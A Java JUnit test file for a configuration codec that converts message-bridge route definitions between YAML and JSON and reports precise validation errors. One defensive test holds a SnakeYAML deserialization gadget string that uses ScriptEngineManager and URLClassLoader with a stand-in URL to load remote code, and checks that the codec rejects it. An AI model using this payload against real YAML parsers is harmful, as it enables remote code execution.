package io.github.tokitaari.omb.config;

import static org.assertj.core.api.Assertions.assertThat;

import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

import org.junit.jupiter.api.Test;

/**
 * Reading and writing the route configuration as YAML or JSON, with precise errors for the
 * editor. See docs/testing/test-catalog.md (T-49).
 */
class ConfigCodecTest {

    private final ConfigCodec codec = new ConfigCodec();

    private static final String YAML = """
            omb:
              smb:
                nas:
                  host: nas.example
                  share: Shared
                  username: omb
                  password: ${OMB_SMB_NAS_PASSWORD}
              routes:
                - id: orders
                  source: {type: ibmmq, queue: DEV.QUEUE.1}
                  target: {type: rabbitmq, queue: orders.out}
                  filter: "$simple{body} != 'skip'"
                  redelivery: {max-redeliveries: 3, initial-delay: 500ms, max-delay: 30s}
                  dead-letter: {type: smb, connection: nas, directory: dead}
            """;

    private static final String JSON = """
            {"omb": {
              "smb": {"nas": {"host": "nas.example", "share": "Shared", "username": "omb",
                              "password": "${OMB_SMB_NAS_PASSWORD}"}},
              "routes": [{
                "id": "orders",
                "source": {"type": "ibmmq", "queue": "DEV.QUEUE.1"},
                "target": {"type": "rabbitmq", "queue": "orders.out"},
                "filter": "$simple{body} != 'skip'",
                "redelivery": {"max-redeliveries": 3, "initial-delay": "500ms", "max-delay": "30s"},
                "dead-letter": {"type": "smb", "connection": "nas", "directory": "dead"}
              }]
            }}
            """;

    @Test
    void readsYamlAndJsonIntoTheSameConfiguration() {
        ConfigCodec.Result yaml = codec.read(YAML, ConfigFormat.YAML);
        ConfigCodec.Result json = codec.read(JSON, ConfigFormat.JSON);

        assertThat(yaml.errors()).isEmpty();
        assertThat(json.errors()).isEmpty();
        assertThat(json.config()).isEqualTo(yaml.config());
        BridgeRouteDefinition route = yaml.config().routes().get(0);
        assertThat(route.redelivery().initialDelay()).isEqualTo(Duration.ofMillis(500));
        assertThat(route.deadLetter().type()).isEqualTo(EndpointType.SMB);
        // Placeholders are kept as written; they are resolved only when the configuration is applied.
        assertThat(yaml.config().smb().get("nas").password()).isEqualTo("${OMB_SMB_NAS_PASSWORD}");
        assertThat(route.filter()).isEqualTo("$simple{body} != 'skip'");
    }

    @Test
    void writesCanonicalYamlAndJsonThatReadBackUnchanged() {
        var config = codec.read(YAML, ConfigFormat.YAML).config();

        String yaml = codec.write(config, ConfigFormat.YAML);
        String json = codec.write(config, ConfigFormat.JSON);

        assertThat(codec.read(yaml, ConfigFormat.YAML).config()).isEqualTo(config);
        assertThat(codec.read(json, ConfigFormat.JSON).config()).isEqualTo(config);
        assertThat(yaml).startsWith("omb:\n").contains("dead-letter:", "initial-delay: 500ms", "max-delay: 30s");
        assertThat(json).contains("\"max-redeliveries\" : 3");
        // Writing is stable, so versions can be compared line by line.
        assertThat(codec.write(codec.read(yaml, ConfigFormat.YAML).config(), ConfigFormat.YAML)).isEqualTo(yaml);
    }

    /** T-220 */
    @Test
    void readsAndWritesTheDoneRetentionOfAnSmbSource() {
        String yaml = """
                omb:
                  smb:
                    nas: {host: nas.example, share: Shared, username: omb, password: x}
                  routes:
                    - id: files
                      source: {type: smb, connection: nas, directory: in, done-retention: 30d}
                      target: {type: rabbitmq, queue: files.out}
                """;
        ConfigCodec.Result result = codec.read(yaml, ConfigFormat.YAML);

        assertThat(result.errors()).isEmpty();
        assertThat(result.config().routes().get(0).source().doneRetention()).isEqualTo(Duration.ofDays(30));
        String written = codec.write(result.config(), ConfigFormat.YAML);
        assertThat(written).contains("done-retention: 30d");
        assertThat(codec.read(written, ConfigFormat.YAML).config()).isEqualTo(result.config());
    }

    @Test
    void readsAndWritesServiceBusConnectionsAndEndpoints() {
        String yaml = """
                omb:
                  servicebus:
                    azure: {connection-string: "${OMB_SERVICEBUS_AZURE_CONNECTION_STRING}"}
                    entra: {namespace: contoso.servicebus.windows.net}
                  routes:
                    - id: events
                      source: {type: servicebus, connection: entra, topic: events, subscription: omb, sessions: true}
                      target: {type: servicebus, connection: azure, queue: orders}
                """;
        OmbProperties config = codec.read(yaml, ConfigFormat.YAML).config();

        assertThat(config.servicebus().get("entra").usesEntraId()).isTrue();
        EndpointDefinition source = config.routes().get(0).source();
        assertThat(source.type()).isEqualTo(EndpointType.SERVICEBUS);
        assertThat(source.subscription()).isEqualTo("omb");
        assertThat(source.sessions()).isTrue();
        String written = codec.write(config, ConfigFormat.YAML);
        assertThat(written).contains("connection-string: ${OMB_SERVICEBUS_AZURE_CONNECTION_STRING}",
                "namespace: contoso.servicebus.windows.net", "topic: events", "subscription: omb", "sessions: true");
        assertThat(written).doesNotContain("sessions: false");
        assertThat(codec.read(written, ConfigFormat.YAML).config()).isEqualTo(config);
        assertThat(codec.read(codec.write(config, ConfigFormat.JSON), ConfigFormat.JSON).config()).isEqualTo(config);
    }

    @Test
    void reportsUnknownKeysWithTheirPath() {
        String typo = YAML.replace("target: {type: rabbitmq", "taget: {type: rabbitmq");

        assertThat(codec.read(typo, ConfigFormat.YAML).errors())
                .anySatisfy(e -> assertThat(e).contains("omb.routes[0].taget").contains("unknown"));
    }

    @Test
    void reportsValidationErrorsOfTheRouteModel() {
        String noDeadLetter = YAML.replace("      dead-letter: {type: smb, connection: nas, directory: dead}\n", "");
        assertThat(codec.read(noDeadLetter, ConfigFormat.YAML).errors())
                .anySatisfy(e -> assertThat(e).contains("orders").contains("dead-letter"));

        String badType = YAML.replace("type: ibmmq", "type: kafka");
        assertThat(codec.read(badType, ConfigFormat.YAML).errors())
                .anySatisfy(e -> assertThat(e).contains("omb.routes[0].source.type").contains("kafka"));

        String unknownConnection = YAML.replace("connection: nas", "connection: other");
        assertThat(codec.read(unknownConnection, ConfigFormat.YAML).errors())
                .anySatisfy(e -> assertThat(e).contains("unknown smb connection 'other'"));
    }

    @Test
    void reportsSyntaxErrorsAndAWrongRoot() {
        assertThat(codec.read("omb: [unclosed", ConfigFormat.YAML).errors()).hasSize(1)
                .allSatisfy(e -> assertThat(e).containsIgnoringCase("syntax"));
        assertThat(codec.read("{\"omb\": ", ConfigFormat.JSON).errors()).hasSize(1);
        assertThat(codec.read("routes: []", ConfigFormat.YAML).errors())
                .containsExactly("the document must start with the key 'omb'");
        assertThat(codec.read("", ConfigFormat.YAML).errors()).isNotEmpty();
    }

    @Test
    void emptyConfigurationIsValid() {
        ConfigCodec.Result result = codec.read("omb: {}", ConfigFormat.YAML);
        assertThat(result.errors()).isEmpty();
        assertThat(result.config().routes()).isEmpty();
    }

    @Test
    void readsTheShippedExampleConfigurations() throws Exception {
        for (String file : new String[] {"config/example-routes.yml", "e2e/values-e2e.yaml"}) {
            String text = Files.readString(Path.of(file));
            if (file.startsWith("e2e")) {
                // The Helm values carry the bridge configuration as the string "config".
                text = new org.yaml.snakeyaml.Yaml().<java.util.Map<String, Object>>load(text).get("config").toString();
            }
            assertThat(codec.read(text, ConfigFormat.YAML).errors()).as(file).isEmpty();
        }
    }

    @Test
    void refusesYamlTagsThatCouldCreateObjects() {
        String evil = "omb: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://x\"]]]]";
        assertThat(codec.read(evil, ConfigFormat.YAML).errors()).isNotEmpty();
    }

    @Test
    void seedingTakesOnlyRoutesAndSmbFromASpringConfigurationFile() {
        ConfigCodec.Result seed = codec.readSeed("""
                spring:
                  rabbitmq: {host: rabbit}
                omb:
                  ibmmq: {queue-manager: QM1}
                  ui:
                    users: [{username: a, password: b, roles: admin}]
                  routes:
                    - id: r1
                      source: {type: rabbitmq, queue: a}
                      target: {type: rabbitmq, queue: b}
                """);
        assertThat(seed.errors()).isEmpty();
        assertThat(seed.config().routes()).extracting(BridgeRouteDefinition::id).containsExactly("r1");

        assertThat(codec.readSeed("spring: {}").config().routes()).isEmpty();
        assertThat(codec.readSeed("omb:\n  routes:\n    - id: r1\n      sorce: {}\n").errors())
                .anySatisfy(e -> assertThat(e).contains("omb.routes[0].sorce"));
    }
}
